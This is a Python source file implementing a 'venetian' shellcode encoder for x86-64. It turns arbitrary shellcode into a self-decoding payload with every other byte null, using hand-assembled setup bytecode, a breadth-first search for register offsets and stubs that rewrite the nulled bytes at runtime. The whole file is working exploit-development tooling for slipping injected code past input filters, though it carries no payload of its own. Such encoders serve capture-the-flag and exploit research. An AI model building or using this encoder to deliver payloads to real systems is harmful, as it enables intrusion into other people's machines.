from __future__ import annotations

from collections import deque

REGISTERS = {
    'rax': 0,
    'rcx': 1,
    'rdx': 2,
    'rbx': 3,
    'rsp': 4,
    'rbp': 5,
    'rsi': 6,
    'rdi': 7,
}

ZERO_REG = {
    'al': 0,
    'cl': 1,
    'dl': 2,
    'bl': 3,
    'ah': 4,
    'ch': 5,
    'dh': 6,
    'bh': 7,
}

# we can't do `add byte ptr [rsp], xx`
ZERO_RM = REGISTERS.copy()
del ZERO_RM['rsp']

# example out: `mov byte ptr [rax+0x0], bl`
def gen_zero_pad(rm: str = 'rax', reg: str = 'bl') -> bytes:
    if rm not in ZERO_RM:
        raise VenetianException(f'cannot generate padding with {rm} as R/M')
    elif reg not in ZERO_REG:
        raise VenetianException(f'cannot generate padding with {reg} as REG')

    byte = 1 << 6 | ZERO_REG[reg] << 3 | REGISTERS[rm]

    return bytes([0x00, byte, 0x00])

# example out: `add al, bl`
def gen_add_opcode(rm: str, reg: str) -> bytes:
    if rm not in ZERO_REG:
        raise VenetianException(f'cannot generate add R/M, REG with {rm} as R/M')
    if reg not in ZERO_REG:
        raise VenetianException(f'cannot generate add R/M, REG with {reg} as REG')

    byte = 0b11000000 | ZERO_REG[reg] << 3 | ZERO_REG[rm]

    return bytes([0x00, byte]) # don't forget about that little-endian thing

def calc_ax_val(offset_logic_len: int, setup_len: int, shellcode: bytes, register_least: int) -> int:
    init_len = setup_len + offset_logic_len
    counter = (register_least + init_len) & 0xFF

    mov_len = calc_mov_stub_len(counter, shellcode)
    ax = register_least + init_len + mov_len
    if ax > 0xffff:
        raise VenetianException(f"I can't create this shellcode because I need to set ax = {ax} which is impossible (technically possible)")

    return ax

# maybe not really optimized, but the logic is clear
def calc_mov_stub_len(counter: int, shellcode: bytes) -> int:
    len = 0
    to_change = shellcode[::2] # every even byte
    for byte in to_change:
        if byte == 0x00:
            counter += 2
            len     += 2
        else:
            counter += 2
            len     += 8

        if counter & 0x100:
            counter = counter & 0xff
            len     += 2

    return len

class VenetianException(Exception):
    pass

class VenetianShellcode:
    def __init__(self):
        self._zero_reg: str
        self._zero_pad: bytes
        self._one_reg: str
        self._debug: bool = False

    def _debug_print(self, message: str):
        if self._debug:
            print(message)

    def _gen_setup(self, register: str, even_nulled: tuple[str, str] | None, padding: int) -> bytes:
        # TODO: rewrite this horrible explanation
        # I suppose I need to explain this
        # I used bytecode directly because keystone is too intelligent and optimizes one thing that holds the entire thing together
        #
        # Shortly, this setup's execution should consistently output something like this:
        # rax = address
        # rbx = 0x????????????00[00/01] (depends on where the address was contained)
        # rcx = 0x????????????00[01/00]
        # rdx = 0x????????????0002

        setup = b''

        # TEMPORARY SOLUTION!!
        # IT HAS A CHANCE OF SEGFAULTING
        if even_nulled:
            setup += b'\x00\xff'*(padding//2) # add bh, bh
            setup += gen_zero_pad(even_nulled[0], even_nulled[1])
        else:
            setup += b'\x04\x00'*(padding//2) # add al, 0

        # edge case. i don't wanna accidentaly zero an address.
        if register != 'rbx':
            setup += b'\xb3\x00' # mov bl, 0
            self._zero_reg = 'bl'
            self._one_reg = 'cl'
        else:
            setup += b'\xb1\x00' # mov cl, 0
            self._zero_reg = 'cl'
            self._one_reg = 'bl'

        self._debug_print(f'ZERO REG: {self._zero_reg}')
        self._debug_print(f'ONE REG:  {self._one_reg}')

        zero_pad     = gen_zero_pad(register if register != 'rsp' else 'rbp', self._zero_reg)
        zero_pad_rax = gen_zero_pad('rax', self._zero_reg)

        # puts provided address in rax AND makes a 1 out of 0 in the way
        setup += bytes([0b01010000 | REGISTERS[register]]) # push {register}
        setup += zero_pad
        setup += b'\x6a\x00' # push 0
        setup += b'\x54'     # push rsp
        setup += zero_pad
        setup += b'\x58'     # pop rax (so that rax = rsp = [0])
        setup += zero_pad
        setup += b'\xfe\x00' # inc byte ptr [rax]
        setup += b'\x59' if self._one_reg == 'cl' else b'\x5b' # either pop rcx or pop rbx

        # zeroes some registers for usage in the next step
        setup += zero_pad_rax
        setup += b'\xb2\x00' # mov dl, 0
        setup += b'\xb7\x00' # mov bh, 0

        # puts that address (finally)
        setup += b'\x58'     # pop rax (so rax points to that memory)

        # makes dl = 2
        setup += b'\x00\xca' if self._one_reg == 'cl' else b'\x00\xda' # add dl, cl OR add dl, bl
        setup += b'\x00\xd2' # add dl, dl

        self._zero_pad = zero_pad_rax

        return setup

    def _gen_mov_stub(self, counter: int, shellcode: bytes) -> bytes:
        mov_stub = b''
        to_change = shellcode[::2] # every even byte
        for byte in to_change:
            if byte == 0x00: # we don't need to change byte if it's already zero
                counter += 2
                part = b'\x00\xd0' # add al, dl
            else:
                # add byte ptr [rax], bl
                # mov byte ptr [rax], BYTE
                # add al, dl
                part =  self._zero_pad
                part += bytes([0xc6, 0x00, byte])
                part += b'\x00\xd0'
                counter += 2

            # check overflow
            if counter & 0x100:
                part += b'\x00\xcc' if self._one_reg == 'cl' else b'\x00\xdc' # add ah, cl OR add ah, bl
                counter = counter & 0xff

            mov_stub += part

        return mov_stub

    def _gen_offset_logic(self, target: tuple[int, int], steps_count: int) -> bytes | None:
        # i hate when i have warnings in my ide
        start: tuple[int, int, int] = (0, 0, 0)
        queue: deque[tuple[tuple[int, int, int], list[bytes]]] = deque([(start, [])])
        visited: set[tuple[int, int, int]] = {start}

        # simple BFS search
        # faster than z3 :)
        while queue:
            current, commands = queue.popleft()

            self._debug_print(f'   CURRENT: {current[0:2]}, TARGET: {target}')
            if current[0:2] == target:
                bytecode = b''
                for opcode in commands:
                    bytecode += opcode
                self._debug_print(f'    **BYTECODE: {bytecode}**')
                return bytecode

            if len(commands) >= steps_count:
                continue

            next_steps = [
                (gen_add_opcode('bh', self._one_reg), (current[0], current[1], (current[2]+1 & 0xFF))),
                (gen_add_opcode('bh', 'dl'),          (current[0], current[1], (current[2]+2 & 0xFF))),
                (gen_add_opcode('bh', 'bh'),          (current[0], current[1], (current[2]*2 & 0xFF))),
                (gen_add_opcode('al', 'bh'),          ((current[0] + current[2]) & 0xFF, current[1], current[2])),
                (gen_add_opcode('ah', 'bh'),          (current[0], (current[1] + current[2]) & 0xFF, current[2])),
            ]

            for opcode, next_state in next_steps:
                if next_state not in visited:
                    visited.add(next_state)
                    queue.append((next_state, commands + [opcode]))

        return None

    def _gen_add_stub(self, register_least: int, offset: int, limit: int, setup_len: int, shellcode: bytes) -> bytes:
        init_ax = register_least+offset

        for step in range(limit+1):
            target_ax = calc_ax_val(step*2, setup_len, shellcode, register_least)
            delta_al = ((target_ax & 0xFF) - (init_ax & 0xFF)) & 0xFF
            delta_ah = ((target_ax >> 8) - (init_ax >> 8)) & 0xFF

            self._debug_print(f' STEP COUNT: {step}')
            self._debug_print(f'  INIT_AX:   {hex(init_ax)}')
            self._debug_print(f'  TARGET_AX: {hex(target_ax)}')
            self._debug_print(f'  BFS_DELTA: {hex((delta_ah << 8) | delta_al)}')

            res = self._gen_offset_logic((delta_al, delta_ah), step)

            # it can return b'', so "!= None" is crucial
            if res != None:
                return res

        raise VenetianException(f"Whoops! it looks like I couldn't make it into add_stub_limit ({limit})")

    def encode(self, shellcode: bytes, register: str = 'rax', register_least: int = 0, offset: int = 0, even_nulled: tuple[str, str] | None = None, padding: int = 0, add_stub_limit: int = 15, debug: bool = False):
        """
        encodes your shellcode into a venetian one
        @param shellcode: bytes of shellcode that needs to be encoded
        @param register: the register that contains the shellcode pointer. supported registers: rax, rcx, rdx, rbx, rbp, rsi, rdi (default=rax)
        @param register_least: least significant byte of address stored in `register` (default=0)
        @param offset: the offset. calculated by this formula: register_address - actual_address (default=0)
        @param even_nulled: if set, every even byte will be nulled instead of every odd. ODD: `FF 00 FF 00 ...`, EVEN: `00 FF 00 FF ...`. Example: `even_nulled=('rax', 'bl')`. First element should be register that has a valid, writable address, and the second is 1-byte register that will be written upon that address (typically ('rbp', '[ANYTHING]') should work just fine) (default=None)
        @param padding: count of bytes to prepend to the actual shellcode, must be divisible by 2 (to prevent UB). offset, if presented, should point at the start of the padding, not the shellcode. (default=0)
        @param add_stub_limit: limit of add stub (default=15)
        @param debug: prints debug messages (default=False)
        @return: encoded shellcode ;3 (with zeroes)
        """
        if register.lower() not in REGISTERS:
            raise VenetianException(f"register {register.lower()} is not valid or cannot be used (allowed registers: rax, rcx, rdx, rbx, rsp, rbp, rsi, rdi)")
        if even_nulled != None:
            if even_nulled[0].lower() not in ZERO_RM:
                raise VenetianException(f"register {even_nulled[0].lower()} is not valid or cannot be used for first null pad (allowed registers: rax, rcx, rdx, rbx, rbp, rsi, rdi)")
            if even_nulled[1].lower() not in ZERO_REG:
                raise VenetianException(f"register {even_nulled[1].lower()} is not valid or cannot be used for first null pad (allowed registers: al, cl, dl, bl, ah, ch, dh, bh)")
        if padding % 2:
            raise VenetianException("padding must be divisible by 2")

        if offset > 0xFFF:
            print("hey! just wanted to say that big offsets MAY NOT WORK. the register's address and an actual one must share the same 6 upper bytes")

        self._debug = debug

        register_least &= 0xFFFF

        self._debug_print("SETUP GENERATION")
        setup    = self._gen_setup(register.lower(), even_nulled, padding)
        self._debug_print("ADD STUB GENERATION")
        add_stub = self._gen_add_stub(register_least, offset, add_stub_limit, len(setup), shellcode)
        self._debug_print("MOV STUB GENERATION")
        mov_stub = self._gen_mov_stub((register_least+len(setup+add_stub)) & 0xFF, shellcode)

        last_part = bytearray()
        for i in range(len(shellcode)):
            if i % 2:
                last_part.append(shellcode[i])
            else:
                last_part.append(0x00)

        payload = setup + add_stub + mov_stub + last_part

        for idx, byte in enumerate(payload[0 if even_nulled else 1::2]):
            if byte != 0x00:
                raise VenetianException(f"{hex(idx)} byte should be zero, but it's not! This is a bug, you should report it.")

        return payload
